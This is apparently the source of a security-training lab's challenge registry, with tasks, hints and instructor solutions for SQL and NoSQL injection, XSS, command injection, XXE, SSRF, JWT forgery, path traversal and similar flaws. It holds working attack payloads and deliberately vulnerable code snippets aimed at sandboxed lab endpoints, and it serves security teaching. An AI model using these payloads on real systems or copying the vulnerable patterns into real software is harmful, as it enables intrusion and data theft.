"""Hands-on challenge engine for the VulnBank Academy.

Responsibilities:
  * a server-side registry of challenges (metadata, difficulty, student-facing
    task, progressive hints, and -- instructor-only -- the full solution);
  * dedicated, isolated vulnerable endpoints per challenge (nothing here shares
    state with the main banking tables except where a challenge is explicitly
    about the main app, e.g. IDOR);
  * SERVER-SIDE validation: a lab is only "solved" when the backend observes the
    exploit condition (a hidden record pulled, an admin bot that rendered a
    stored payload, a cross-tenant object actually read, a forged flag matched).
    There is no front-end-only completion.

Flags are per-challenge constants checked on the server. Students submit the
flag (or trigger an auto-detected condition) to /api/challenges/<id>/submit.
"""
import hashlib
import hmac
import json
import os
import time

from . import config, db
from .framework import HTTPError

# ------------------------------------------------------------------ flags
# Derived from a server secret so students can't guess them, and stable across
# a reset so an instructor can pre-share an answer key from the instructor API.
_FLAG_SECRET = "vulnbank-academy-flag-salt"


def flag_for(cid):
    return "FLAG{" + hashlib.sha256((_FLAG_SECRET + ":" + cid).encode()).hexdigest()[:20] + "}"


def now():
    return time.strftime("%Y-%m-%dT%H:%M:%S", time.gmtime())


# ------------------------------------------------------------------ registry
# Each entry:
#   id, owasp (A01..A10), title, difficulty, objective, scenario,
#   target (URL/route students work against), creds (optional demo creds),
#   starting, task, hints [progressive],
#   solution { root_cause, vuln_code, methodology, burp, payload, remediation,
#              secure_code, walkthrough }  <- INSTRUCTOR MODE ONLY
#   verify: name of the server-side validation strategy
CHALLENGES = []


def _c(**kw):
    kw.setdefault("difficulty", "medium")
    kw.setdefault("hints", [])
    CHALLENGES.append(kw)


_c(
    id="sqli-auth-bypass", owasp="A05", title="SQL Injection - Authentication Bypass",
    difficulty="apprentice",
    objective="Log in to the isolated store as the administrator without knowing the password.",
    scenario="A legacy login screen builds its SQL query by string concatenation. Bypass authentication and sign in as 'administrator'.",
    target="/api/lab/sqli-auth-bypass/login (POST {username,password})",
    creds="A low-privilege account exists: wiener / peter (optional, for baseline testing).",
    starting="You know the admin username is 'administrator'. You do NOT know its password.",
    task="Authenticate as 'administrator'. On success the server returns the flag.",
    hints=[
        "The username and password are placed directly into a SQL string.",
        "A SQL comment (--) can truncate the rest of the query after the username.",
        "Try username: administrator'--  with any password.",
    ],
    verify="auto",  # solved automatically when the vulnerable login returns the admin row
    solution={
        "root_cause": "Query built via f-string: `... WHERE username='{u}' AND password='{p}'`.",
        "vuln_code": "sql = f\"SELECT * FROM challenge_users WHERE challenge_id='sqli-auth-bypass' AND username='{u}' AND password='{p}'\"",
        "methodology": "Comment out the password check with --, or use ' OR role='admin'--.",
        "burp": "Intercept POST /api/lab/sqli-auth-bypass/login, change username to administrator'-- , forward.",
        "payload": "{\"username\": \"administrator'--\", \"password\": \"x\"}",
        "remediation": "Use a parameterised query and verify a hashed password with constant-time comparison.",
        "secure_code": "db.one(\"SELECT * FROM challenge_users WHERE challenge_id=? AND username=?\", (cid, u)) then bcrypt.checkpw(...)",
        "walkthrough": "The login concatenates input into SQL. `administrator'--` closes the username string and comments out `AND password=...`, so the admin row is returned and the flag is issued.",
    },
)

_c(
    id="sqli-hidden-records", owasp="A05", title="SQL Injection - Retrieve Hidden Records",
    difficulty="apprentice",
    objective="Use UNION-based SQL injection to read a record you are not supposed to see.",
    scenario="An account-lookup search filters by a public nickname. A hidden customer ('carlos') holds a secret note. Extract it.",
    target="/api/lab/sqli-hidden-records/search?q=",
    starting="The search only returns 'public' rows. carlos' record is marked hidden.",
    task="Retrieve carlos' secret_note via injection and submit it as the flag.",
    hints=[
        "The q parameter is concatenated into the SQL WHERE clause.",
        "The query selects a fixed set of columns -- a UNION must match that column count.",
        "Try: q=' UNION SELECT username, secret_note FROM challenge_users WHERE secret_note LIKE 'FLAG%'-- ",
    ],
    verify="flag",  # student submits the extracted FLAG{...}
    solution={
        "root_cause": "String-built SQL in the search with no parameterisation and a visibility filter that injection removes.",
        "vuln_code": "sql = f\"SELECT username, secret_note FROM challenge_users WHERE challenge_id='sqli-hidden-records' AND username LIKE '%{q}%' AND visible=1\"",
        "methodology": "Determine column count, then UNION SELECT the hidden row.",
        "burp": "Send the search request to Repeater, iterate UNION payloads until the hidden note appears.",
        "payload": "q=' UNION SELECT username, secret_note FROM challenge_users WHERE secret_note LIKE 'FLAG%'-- ",
        "remediation": "Parameterise the query; enforce the visibility filter in code that injection cannot bypass.",
        "secure_code": "db.q('SELECT ... WHERE username LIKE ? AND visible=1', (f'%{q}%',))",
        "walkthrough": "The injected UNION appends carlos' secret_note (the flag) to the result set.",
    },
)

_c(
    id="sqli-blind", owasp="A05", title="Blind SQL Injection - Boolean-Based",
    difficulty="practitioner",
    objective="Extract data through a true/false oracle that returns no data directly.",
    scenario="A 'check username availability' endpoint only answers exists:true/false. Use it to extract the admin password character by character.",
    target="/api/lab/sqli-blind/check?username=",
    starting="The endpoint returns {\"exists\": true|false}. No error messages, no data.",
    task="Extract the administrator password, then submit it. (The flag is stored as that account's secret_note; submit the flag you can read once you prove extraction, or submit the recovered password.)",
    hints=[
        "The username value is concatenated into a WHERE clause whose result drives the boolean.",
        "Use SUBSTR()/ASCII() with a condition to leak one character at a time.",
        "administrator' AND SUBSTR(password,1,1)='b'-- toggles exists true/false by guessed char.",
    ],
    verify="flag",
    solution={
        "root_cause": "Boolean response reflects an injectable predicate.",
        "vuln_code": "exists = bool(db.q(f\"SELECT 1 FROM challenge_users WHERE challenge_id='sqli-blind' AND username='{u}'\"))",
        "methodology": "Binary/linear search each password character using SUBSTR + ASCII comparisons.",
        "burp": "Use Intruder (Cluster bomb) over position+char, grep 'exists\":true'.",
        "payload": "administrator' AND SUBSTR(password,1,1)>'m'-- ",
        "remediation": "Parameterise; return a uniform response; rate-limit.",
        "secure_code": "db.q('SELECT 1 FROM challenge_users WHERE username=?', (u,))",
        "walkthrough": "The oracle leaks the admin password; that account's secret_note is the flag.",
    },
)

_c(
    id="nosql-auth-bypass", owasp="A05", title="NoSQL Injection - Authentication Bypass",
    difficulty="apprentice",
    objective="Bypass a document-store login using a query operator.",
    scenario="A login accepts a JSON body and matches it as a NoSQL query. Authenticate as admin without the password.",
    target="/api/lab/nosql-auth-bypass/login (POST {username,password})",
    starting="username is 'admin'. The password field is matched as-is against the stored value.",
    task="Authenticate as admin using an operator injection; the server returns the flag.",
    hints=[
        "The password you send is used directly as a match condition.",
        "Operators like {\"$ne\": \"x\"} match 'not equal to x'.",
        "Send {\"username\": \"admin\", \"password\": {\"$ne\": \"x\"}}.",
    ],
    verify="auto",
    solution={
        "root_cause": "Request body operators are passed straight into the query matcher.",
        "vuln_code": "match(username == body.username and password_matches(body.password))",
        "methodology": "Replace the password string with {\"$ne\": ...} or {\"$gt\": \"\"}.",
        "burp": "Change the JSON password to {\"$ne\":\"x\"} and forward.",
        "payload": "{\"username\":\"admin\",\"password\":{\"$ne\":\"x\"}}",
        "remediation": "Reject non-string credentials; validate types before querying.",
        "secure_code": "if not isinstance(pw, str): raise HTTPError(400)",
        "walkthrough": "The $ne operator always matches, so the admin document is returned.",
    },
)

_c(
    id="stored-xss-support", owasp="A05", title="Stored XSS - Support Ticket to Admin",
    difficulty="practitioner",
    objective="Store a script in a support ticket that executes when the admin views it.",
    scenario="Customers open support tickets. An admin reviewer opens each ticket in a dashboard that renders the message as raw HTML. Prove stored XSS fires in the admin's browser.",
    target="Submit: POST /api/lab/stored-xss-support/ticket  |  Admin view: GET /api/lab/stored-xss-support/admin-view/{id}",
    starting="Your ticket is stored server-side. An automated 'admin bot' opens new tickets a moment later.",
    task="Create your own support ticket. Investigate how the admin dashboard renders it. Prove that untrusted input can execute in the admin's browser, then claim your flag. (You write the test input yourself - nothing is pre-filled.)",
    hints=[
        "The ticket message is rendered without HTML encoding on the admin view.",
        "You need the admin's browser to make a request back to the lab's beacon endpoint.",
        "Use: <img src=x onerror=\"fetch('/api/lab/stored-xss-support/beacon?id=YOURTICKETID')\"> -- the admin bot executes it for you.",
    ],
    verify="auto",
    solution={
        "root_cause": "Ticket message rendered via raw HTML interpolation on the admin dashboard.",
        "vuln_code": "html(f\"<div class='msg'>{ticket['message']}</div>\")  # no escaping",
        "methodology": "Inject an <img onerror> (or <script>) that beacons the lab to prove execution in the victim context.",
        "burp": "POST the ticket with the payload; the admin-bot render triggers the beacon; watch the event log.",
        "payload": "<img src=x onerror=\"fetch('/api/lab/stored-xss-support/beacon?id='+window.__tid)\">",
        "remediation": "HTML-encode on output; add a strict CSP; never render untrusted HTML.",
        "secure_code": "html.escape(ticket['message'])",
        "walkthrough": "The admin view renders the stored payload; the simulated admin browser executes it and hits /beacon, which the server records and awards the flag.",
    },
)

_c(
    id="reflected-xss-search", owasp="A05", title="Reflected XSS - Search",
    difficulty="apprentice",
    objective="Get a script to execute via a reflected parameter.",
    scenario="A product search echoes your query back into the page without encoding.",
    target="/api/lab/reflected-xss-search/page?q=",
    starting="The q parameter is reflected verbatim into the HTML response.",
    task="Craft a q value that executes script and calls the lab beacon with your student name, then submit.",
    hints=[
        "View the raw HTML response to confirm your input is reflected unencoded.",
        "Break out of the surrounding context and inject a <script> or event handler.",
        "q=<script>fetch('/api/lab/reflected-xss-search/beacon?who=me')</script>",
    ],
    verify="auto",
    solution={
        "root_cause": "Reflected input without output encoding.",
        "vuln_code": "f\"<p>Results for: {q}</p>\"",
        "methodology": "Inject a script/handler that beacons the lab.",
        "burp": "Repeater: set q to the payload, render in the embedded browser.",
        "payload": "<script>fetch('/api/lab/reflected-xss-search/beacon?who=me')</script>",
        "remediation": "HTML-encode reflected values; CSP.",
        "secure_code": "html.escape(q)",
        "walkthrough": "Opening the crafted URL executes the beacon which the server records.",
    },
)

_c(
    id="dom-xss-fragment", owasp="A05", title="DOM-Based XSS - URL Fragment",
    difficulty="practitioner",
    objective="Trigger XSS purely client-side via a dangerous DOM sink.",
    scenario="A statement viewer reads location.hash and writes it into innerHTML.",
    target="/api/lab/dom-xss-fragment/page (open with #payload)",
    starting="No server round-trip is needed; the sink is document.getElementById('o').innerHTML.",
    task="Open the page with a fragment payload that beacons the lab, then submit.",
    hints=[
        "The value after # is written to innerHTML unsanitised.",
        "An <img onerror> runs without needing <script>.",
        "#<img src=x onerror=\"fetch('/api/lab/dom-xss-fragment/beacon')\">",
    ],
    verify="auto",
    solution={
        "root_cause": "Client writes location.hash into innerHTML.",
        "vuln_code": "o.innerHTML = decodeURIComponent(location.hash.slice(1))",
        "methodology": "Place an onerror payload in the fragment.",
        "burp": "N/A (client-side); use the browser.",
        "payload": "#<img src=x onerror=\"fetch('/api/lab/dom-xss-fragment/beacon')\">",
        "remediation": "Use textContent; sanitise with DOMPurify.",
        "secure_code": "o.textContent = decodeURIComponent(location.hash.slice(1))",
        "walkthrough": "The browser renders the fragment payload and the beacon fires client-side.",
    },
)

_c(
    id="cmd-injection", owasp="A05", title="OS Command Injection (sandboxed)", difficulty="practitioner",
    objective="Chain an extra command onto a diagnostic ping and read the flag file.",
    scenario="A network tool pings a host you supply. The host is concatenated into a shell command (executed by a safe simulator).",
    target="/api/lab/cmd-injection/ping (POST {host})",
    starting="The flag lives in the simulated file /opt/lab/flag.txt.",
    task="Inject a command that prints the flag file and submit the flag.",
    hints=[
        "Shell metacharacters (; && |) chain commands.",
        "cat reads files in the simulated filesystem.",
        "host = 127.0.0.1; cat /opt/lab/flag.txt",
    ],
    verify="flag",
    solution={
        "root_cause": "Host concatenated into a shell string.",
        "vuln_code": "sim_shell(f'ping -c 1 {host}')",
        "methodology": "Append ; cat /opt/lab/flag.txt.",
        "burp": "POST ping with the injected host.",
        "payload": "127.0.0.1; cat /opt/lab/flag.txt",
        "remediation": "argv list, shell=False, validate host.",
        "secure_code": "subprocess.run(['ping','-c','1',host], shell=False)",
        "walkthrough": "The simulator interprets the chained cat and returns the flag file contents.",
    },
)

_c(
    id="ssti-greeting", owasp="A05", title="Server-Side Template Injection", difficulty="practitioner",
    objective="Break out of a template to read server context.",
    scenario="A greeting feature renders a template string you control.",
    target="/api/lab/ssti-greeting/render (POST {template})",
    starting="The template is evaluated server-side with access to a context object.",
    task="Read the lab secret from the template context and submit it as the flag.",
    hints=[
        "Confirm evaluation with {{ 7*7 }}.",
        "The context exposes a 'secret' value.",
        "{{ secret }} or {{ config.flag }}.",
    ],
    verify="flag",
    solution={
        "root_cause": "User string rendered as a template with sensitive context.",
        "vuln_code": "render_template(user_tpl, {'secret': FLAG})",
        "methodology": "Probe {{7*7}}, then read context vars.",
        "burp": "Repeater: vary the template body.",
        "payload": "{{ secret }}",
        "remediation": "Never render user templates; logic-less substitution only.",
        "secure_code": "string.Template(fixed).safe_substitute(...)",
        "walkthrough": "The engine evaluates {{ secret }} to the flag.",
    },
)

_c(
    id="xxe-invoice", owasp="A05", title="XML External Entity (XXE)", difficulty="practitioner",
    objective="Read a local file via an external entity.",
    scenario="An invoice upload parses XML with external entities enabled (simulated).",
    target="/api/lab/xxe-invoice/parse (POST application/xml)",
    starting="The flag file is /opt/lab/xxe_flag.txt in the simulated FS.",
    task="Define an external entity that reads the flag file and have it reflected back.",
    hints=[
        "Declare a DOCTYPE with an ENTITY using SYSTEM.",
        "Reference the entity inside an element that is echoed back.",
        "<!DOCTYPE x [<!ENTITY e SYSTEM \"/opt/lab/xxe_flag.txt\">]> ... &e;",
    ],
    verify="flag",
    solution={
        "root_cause": "DTD/external entity resolution enabled.",
        "vuln_code": "expand entities then parse",
        "methodology": "SYSTEM entity -> echoed element.",
        "burp": "Send the XML body in Repeater.",
        "payload": "<?xml version=\"1.0\"?><!DOCTYPE p [<!ENTITY e SYSTEM \"/opt/lab/xxe_flag.txt\">]><invoice><note>&e;</note></invoice>",
        "remediation": "Disable DTD + external entities.",
        "secure_code": "parser with resolve_entities=False, forbid_dtd=True",
        "walkthrough": "The entity expands to the flag file contents inside <note>.",
    },
)

_c(
    id="idor-statement", owasp="A01", title="IDOR - Read Another User's Statement", difficulty="apprentice",
    objective="Access an object belonging to another customer by changing its id.",
    scenario="Each customer has a statement at /api/lab/idor-statement/doc/{id}. Yours is id 3. Another customer's statement holds a flag.",
    target="/api/lab/idor-statement/doc/{id}",
    creds="You are 'you' (student). Your own statement is id 3.",
    starting="Objects are fetched by id with no ownership check.",
    task="Read the other customer's statement (not id 3) and submit the flag it contains.",
    hints=[
        "Try ids other than your own (1, 2, ...).",
        "There is no check that the statement belongs to you.",
        "GET /api/lab/idor-statement/doc/1 reveals the flag.",
    ],
    verify="flag",
    solution={
        "root_cause": "No object-ownership check.",
        "vuln_code": "fetch doc by id only",
        "methodology": "Enumerate the id path segment.",
        "burp": "Intruder over {id}.",
        "payload": "GET /api/lab/idor-statement/doc/1",
        "remediation": "Check owner == current user.",
        "secure_code": "WHERE id=? AND owner=?",
        "walkthrough": "Requesting id 1 returns a statement that isn't yours, containing the flag.",
    },
)

_c(
    id="jwt-none", owasp="A01", title="JWT Manipulation - alg:none", difficulty="practitioner",
    objective="Forge an admin token the server will accept.",
    scenario="An API verifies JWTs but accepts alg:none. Reach an admin-only endpoint.",
    target="/api/lab/jwt-none/admin (send Authorization: Bearer <token>)",
    starting="A normal token is issued at /api/lab/jwt-none/token. The admin endpoint requires role=admin.",
    task="Forge a token with role=admin (alg:none) and call the admin endpoint; it returns the flag.",
    hints=[
        "Decode the issued token; note its header alg.",
        "Set alg to 'none' and drop the signature.",
        "Change the role claim to admin, empty signature segment.",
    ],
    verify="auto",
    solution={
        "root_cause": "Verifier honours alg:none and trusts the role claim.",
        "vuln_code": "if alg=='none': return payload",
        "methodology": "Rebuild header/payload base64url, empty signature.",
        "burp": "JWT Editor extension -> alg none, role admin.",
        "payload": "base64url({alg:none}).base64url({role:admin}).",
        "remediation": "Reject alg:none; verify signature; re-check role server-side.",
        "secure_code": "if alg=='none': reject",
        "walkthrough": "The forged token is accepted and the admin endpoint returns the flag.",
    },
)

_c(
    id="auth-enum-reset", owasp="A07", title="Username Enumeration + Weak Reset", difficulty="apprentice",
    objective="Enumerate a valid user, then abuse a weak reset to take over.",
    scenario="A login reveals whether a username exists; the reset token is a 4-digit code.",
    target="/api/lab/auth-enum-reset/login, /forgot, /reset",
    starting="Find a valid username from responses, request a reset, brute the 4-digit code.",
    task="Reset the victim's password and log in; the server returns the flag on admin login.",
    hints=[
        "Compare login responses for known vs unknown usernames.",
        "The reset code is only 4 digits (0000-9999).",
        "Enumerate 'administrator', request reset, brute the code, then log in.",
    ],
    verify="auto",
    solution={
        "root_cause": "Distinct enumeration responses + low-entropy reset token, no throttle.",
        "vuln_code": "different error strings; token = randint(0,9999)",
        "methodology": "Enumerate -> forgot -> brute 4-digit -> reset -> login.",
        "burp": "Intruder over the 4-digit code.",
        "payload": "code in 0000..9999",
        "remediation": "Uniform responses; long random single-use tokens; rate limit.",
        "secure_code": "secrets.token_urlsafe(32), expiry, single-use",
        "walkthrough": "Brute-forcing the 4-digit reset code lets you set a new password and log in as admin.",
    },
)

_c(
    id="idor-mass-assign", owasp="A01", title="Vertical Privilege Escalation (Mass Assignment)", difficulty="practitioner",
    objective="Escalate your own account to admin via an unexpected field.",
    scenario="A profile-update endpoint copies request fields onto your account record.",
    target="/api/lab/idor-mass-assign/profile (PUT), /whoami (GET)",
    starting="You start as role=user. The update endpoint mass-assigns fields.",
    task="Set your role to admin via the profile update, then call /whoami; admin returns the flag.",
    hints=[
        "The update writes whatever fields you send.",
        "Add a field the UI never exposes.",
        "PUT {\"role\": \"admin\"} then GET /whoami.",
    ],
    verify="auto",
    solution={
        "root_cause": "No allow-list of editable fields.",
        "vuln_code": "for k,v in body: set(user,k,v)",
        "methodology": "Send role=admin in the body.",
        "burp": "Add \"role\":\"admin\" to the PUT body.",
        "payload": "{\"role\":\"admin\"}",
        "remediation": "Allow-list editable fields.",
        "secure_code": "only full_name/phone/address writable",
        "endpoint": "/api/lab/idor-mass-assign/profile",
        "method": "PUT",
        "headers": {"Content-Type": "application/json", "X-Student": "<your name>"},
        "steps": [
            "Check your current role: GET /api/lab/idor-mass-assign/whoami  ->  role is 'user'.",
            "Intercept (Burp) the profile update: PUT /api/lab/idor-mass-assign/profile.",
            "Add an unexpected field to the JSON body: {\"role\": \"admin\"} and forward it.",
            "Re-check: GET /api/lab/idor-mass-assign/whoami  ->  role is now 'admin' and the flag is returned.",
        ],
        "expected_response": "whoami after the update: { \"username\": \"<you>\", \"role\": \"admin\", \"flag\": \"FLAG{...}\", \"solved\": true }",
        "impact": "A normal customer silently becomes an administrator - full account/role takeover.",
        "walkthrough": "The mass-assignment writes role=admin; /whoami then returns the flag.",
    },
)

_c(
    id="race-coupon", owasp="A06", title="Race Condition - Coupon Double-Spend", difficulty="practitioner",
    objective="Redeem a single-use coupon more than once via concurrency.",
    scenario="A per-user single-use coupon is validated with a check-then-act pattern.",
    target="/api/lab/race-coupon/redeem (POST), /balance (GET)",
    starting="Coupon ONCE50 is worth 50 and should be redeemable once per student.",
    task="Redeem it enough times (concurrently) to push your balance past 100; the server then returns the flag.",
    hints=[
        "A single request only ever credits once.",
        "Fire many requests at the same time before the first commits.",
        "Use Burp Turbo Intruder / parallel requests to redeem ONCE50 repeatedly.",
    ],
    verify="auto",
    solution={
        "root_cause": "SELECT-then-INSERT with no atomicity/uniqueness.",
        "vuln_code": "if not redeemed: credit(); mark()",
        "methodology": "Parallel redemptions win the race.",
        "burp": "Turbo Intruder, 20 parallel redeems.",
        "payload": "repeat POST /redeem {\"code\":\"ONCE50\"}",
        "remediation": "Atomic insert with a unique (code,student) constraint.",
        "secure_code": "INSERT ... ON CONFLICT DO NOTHING",
        "walkthrough": "Concurrent redemptions each pass the check; balance exceeds 100 and the flag is awarded.",
    },
)

_c(
    id="misconfig-debug", owasp="A02", title="Security Misconfiguration - Exposed Debug Endpoint", difficulty="apprentice",
    objective="Find an unauthenticated endpoint that leaks secrets and recover the flag.",
    scenario="A developer left a debug surface enabled in production. It returns internal configuration to anyone.",
    target="/api/lab/misconfig-debug/... (discover the debug path)",
    starting="No credentials. Common debug paths: /debug, /info, /status, /config.",
    task="Locate the debug endpoint, read the leaked configuration, and submit the flag it contains.",
    hints=[
        "Content-discovery/forced-browsing finds undocumented endpoints.",
        "Try /api/lab/misconfig-debug/debug.",
        "The response includes a 'flag' field in its config dump.",
    ],
    verify="flag",
    solution={
        "root_cause": "Debug endpoint shipped enabled; dumps config incl. secrets.",
        "vuln_code": "return {'debug': True, 'config': {...secrets...}}",
        "methodology": "Discover the path, read the dump.",
        "burp": "Content discovery against /api/lab/misconfig-debug/*.",
        "payload": "GET /api/lab/misconfig-debug/debug",
        "remediation": "Remove debug endpoints from production builds.",
        "secure_code": "if not DEBUG: raise HTTPError(404)",
        "walkthrough": "The debug endpoint returns a config object containing the flag.",
    },
)

_c(
    id="supply-depconfusion", owasp="A03", title="Software Supply Chain - Dependency Confusion", difficulty="practitioner",
    objective="Show that package resolution trusts an untrusted public mirror over the private registry.",
    scenario="A build resolver picks the highest version across registries. A public mirror advertises an inflated version of an internal package.",
    target="/api/lab/supply-depconfusion/resolve?name=",
    starting="The internal package is 'vb-internal-utils'.",
    task="Resolve the internal package so the untrusted mirror wins; the response reveals the flag.",
    hints=[
        "Resolve the internal package name.",
        "Compare the candidate versions across repositories.",
        "GET /api/lab/supply-depconfusion/resolve?name=vb-internal-utils",
    ],
    verify="flag",
    solution={
        "root_cause": "Highest-version-wins across trust boundaries.",
        "vuln_code": "best = max(candidates, key=version)",
        "methodology": "Request the internal name; the mirror's 99.x wins.",
        "burp": "GET the resolve endpoint, read resolved repo.",
        "payload": "name=vb-internal-utils",
        "remediation": "Pin internal names to the private registry.",
        "secure_code": "if name in INTERNAL: return INTERNAL[name]",
        "walkthrough": "Because the untrusted mirror advertises a higher version, it is chosen and the flag is returned.",
    },
)

_c(
    id="crypto-md5", owasp="A04", title="Cryptographic Failures - Crack a Weak Hash", difficulty="apprentice",
    objective="Recover a plaintext password from a leaked unsalted MD5 hash.",
    scenario="A leaked user table stores passwords as unsalted MD5. Crack the admin's hash.",
    target="/api/lab/crypto-md5/dump  (returns the leaked hashes)",
    starting="The admin password is a common dictionary word.",
    task="Crack the admin's MD5 hash offline and submit the recovered password.",
    hints=[
        "The dump gives you username + md5 hex.",
        "Unsalted MD5 is trivially reversed with a wordlist / online rainbow table.",
        "hashcat -m 0, or compute md5 of common words until it matches.",
    ],
    verify="flag",
    solution={
        "root_cause": "Unsalted MD5 password storage.",
        "vuln_code": "md5(pw)",
        "methodology": "Dictionary/rainbow crack the hash.",
        "burp": "N/A; offline cracking (hashcat/john).",
        "payload": "md5('sunshine') == the admin hash",
        "remediation": "bcrypt/argon2id with per-user salt.",
        "secure_code": "bcrypt.hashpw(pw, gensalt())",
        "walkthrough": "The admin hash is md5('sunshine'); submit 'sunshine'.",
    },
)

_c(
    id="integrity-webhook", owasp="A08", title="Data Integrity - Forge an Unverified Webhook", difficulty="practitioner",
    objective="Forge a payment webhook that the server accepts without signature verification.",
    scenario="A payment provider webhook credits an account. The signature is logged but never checked.",
    target="/api/lab/integrity-webhook/notify (POST)",
    starting="Sending a 'payment.succeeded' event for your account credits it with no valid signature.",
    task="Forge a webhook that credits your account over 1000; the server returns the flag.",
    hints=[
        "The X-Signature header is not validated.",
        "Send event=payment.succeeded with a large amount.",
        '{"event":"payment.succeeded","account":"you","amount":5000}',
    ],
    verify="auto",
    solution={
        "root_cause": "Webhook signature logged, never verified; amount trusted.",
        "vuln_code": "ok = bool(sig)  # never compared",
        "methodology": "POST a fabricated event with any/no signature.",
        "burp": "Repeater: craft the JSON, omit/garbage the signature.",
        "payload": '{"event":"payment.succeeded","account":"you","amount":5000}',
        "remediation": "HMAC-verify the raw body before processing.",
        "secure_code": "if not compare_digest(expected, sig): reject",
        "walkthrough": "The unverified webhook credits your account; crossing 1000 awards the flag.",
    },
)

_c(
    id="logging-bypass", owasp="A09", title="Logging Failures - Attack Without a Trace", difficulty="apprentice",
    objective="Demonstrate that a sensitive action produces no audit log, then forge a misleading log entry.",
    scenario="An admin action endpoint performs privileged operations but never logs them, and a client log sink accepts raw text.",
    target="/api/lab/logging-bypass/promote (POST), /log (POST), /audit (GET)",
    starting="Promote yourself to admin, then check the audit log - the escalation is invisible.",
    task="Escalate silently, then inject a forged log line via the log sink; the server detects the CRLF injection and returns the flag.",
    hints=[
        "The promote action writes no audit entry.",
        "The /log sink writes your text verbatim (newlines included).",
        'Send a log event containing a CRLF that fakes a second log line.',
    ],
    verify="auto",
    solution={
        "root_cause": "Missing audit logging + unsanitised log sink (log injection).",
        "vuln_code": "write(f'{ts} {event}')  # no CRLF stripping",
        "methodology": "Promote silently, then inject \\r\\n + a fake line.",
        "burp": "POST /log with event containing %0d%0a and a forged entry.",
        "payload": '{"event":"ok\\n2099-01-01 actor=admin action=login detail=forged"}',
        "remediation": "Log every privileged action; escape CR/LF; structured logs.",
        "secure_code": "detail.replace('\\n','\\\\n'); audit(actor, action)",
        "walkthrough": "The forged line proves log injection; the server detects it and awards the flag.",
    },
)

_c(
    id="exception-failopen", owasp="A10", title="Exceptional Conditions - Fail-Open Auth", difficulty="apprentice",
    objective="Reach a protected resource by making the auth check throw.",
    scenario="A guard grants access when its verification code raises an exception (fail-open).",
    target="/api/lab/exception-failopen/resource (send a malformed/missing token)",
    starting="A valid token looks like 'Bearer good'. Malformed input makes the check error out.",
    task="Trigger the fail-open path with no/garbage token and read the flag.",
    hints=[
        "What happens if the Authorization header is missing or malformed?",
        "The except branch sets access = granted.",
        "Send no Authorization header at all.",
    ],
    verify="auto",
    solution={
        "root_cause": "except branch defaults to allow.",
        "vuln_code": "try: ok = verify(tok)\nexcept: ok = True",
        "methodology": "Make verify() throw (omit/garble the token).",
        "burp": "Repeater: remove the Authorization header.",
        "payload": "GET /api/lab/exception-failopen/resource  (no auth header)",
        "remediation": "Fail closed on any exception.",
        "secure_code": "except: ok = False",
        "walkthrough": "The missing header makes the verifier throw; the fail-open except grants access and returns the flag.",
    },
)

# ============================================================================
# Expanded catalogue: additional distinct vulnerability classes per category.
# Each has a real isolated endpoint in modules/challenge_labs.py and server-side
# verification. Added to broaden coverage toward the full OWASP request.
# ============================================================================

# ---- A01 Broken Access Control ----
_c(id="idor-transaction", owasp="A01", title="IDOR - Access Another User's Transaction", difficulty="apprentice",
   objective="Read a transaction that belongs to another customer by changing its id.",
   scenario="The banking API returns a transaction by id with no ownership check.",
   target="/api/lab/idor-transaction/txn/{id}", starting="Your own transaction is id 5000.",
   task="Read another customer's transaction (not 5000) and submit the flag it contains.",
   hints=["Try ids other than 5000.", "No ownership check is performed.", "GET /api/lab/idor-transaction/txn/5001"],
   verify="flag",
   solution={"root_cause": "No ownership check on transaction lookup.", "vuln_code": "SELECT * FROM txn WHERE id=?",
             "methodology": "Enumerate the id.", "burp": "Intruder over {id}.", "payload": "GET .../txn/5001",
             "remediation": "WHERE id=? AND owner=?", "secure_code": "check owner==current_user",
             "walkthrough": "Transaction 5001 belongs to another user and holds the flag."})
_c(id="forced-browsing", owasp="A01", title="Forced Browsing - Hidden Admin Page", difficulty="apprentice",
   objective="Reach an admin-only area that is not linked anywhere.",
   scenario="An admin report page exists but is not linked in the UI and has no auth check.",
   target="/api/lab/forced-browsing/... (discover the admin path)", starting="The normal page is /home. Admin paths are guessable.",
   task="Find and open the unlinked admin report; submit the flag.",
   hints=["Guess common admin paths.", "Try /admin, /admin-report, /reports.", "GET /api/lab/forced-browsing/admin-report"],
   verify="flag",
   solution={"root_cause": "Unlinked page with no access control.", "vuln_code": "no auth on /admin-report",
             "methodology": "Content discovery.", "burp": "Content discovery wordlist.", "payload": "GET .../admin-report",
             "remediation": "Enforce authz on every endpoint.", "secure_code": "auth(req,'admin')",
             "walkthrough": "The admin report is reachable by guessing the path and returns the flag."})
_c(id="path-traversal", owasp="A01", title="Path Traversal - Read a Server File", difficulty="practitioner",
   objective="Escape the intended directory to read a restricted file.",
   scenario="A document viewer serves files by name from a documents folder (sandboxed simulated FS).",
   target="/api/lab/path-traversal/view?file=", starting="A statement is at file=statement.txt. The flag file is outside the folder.",
   task="Traverse out of the folder to read the flag file and submit it.",
   hints=["The file parameter is used to build a path.", "../ climbs directories.", "file=../secret/flag.txt"],
   verify="flag",
   solution={"root_cause": "No path normalisation / basename.", "vuln_code": "open(DIR + '/' + name)",
             "methodology": "Inject ../ sequences.", "burp": "Repeater: vary file=.", "payload": "file=../secret/flag.txt",
             "remediation": "basename() / allow-list.", "secure_code": "os.path.basename(name)",
             "walkthrough": "../secret/flag.txt escapes the documents folder and returns the flag."})
_c(id="ssrf-fetch", owasp="A01", title="SSRF - Reach an Internal Service", difficulty="practitioner",
   objective="Make the server request an internal-only resource.",
   scenario="An 'import from URL' feature fetches any URL server-side (simulated internal service).",
   target="/api/lab/ssrf-fetch/import (POST {url})", starting="Public fetches work. An internal admin service lives at http://internal/admin.",
   task="Point the fetch at the internal admin service and submit the flag it returns.",
   hints=["The url is fetched by the server, not your browser.", "Internal hosts your browser can't reach are reachable server-side.", 'url=http://internal/admin'],
   verify="auto",
   solution={"root_cause": "User-controlled server-side fetch, no allow-list.", "vuln_code": "fetch(user_url)",
             "methodology": "Point url at the internal service.", "burp": "Repeater: set url to the internal host.",
             "payload": '{"url":"http://internal/admin"}', "remediation": "Allow-list hosts; block internal ranges.",
             "secure_code": "if host not in ALLOW: reject", "walkthrough": "Fetching http://internal/admin returns the flag."})
_c(id="missing-method-authz", owasp="A01", title="Unauthorized HTTP Methods / Missing API Authorization", difficulty="practitioner",
   objective="Use an HTTP method the UI never exposes to perform a privileged change.",
   scenario="A profile endpoint is read-only in the UI (GET), but DELETE is unprotected.",
   target="/api/lab/missing-method-authz/record/{id}", starting="GET returns a record. The UI offers no delete.",
   task="Delete record 1 via an unauthorized method; the server returns the flag.",
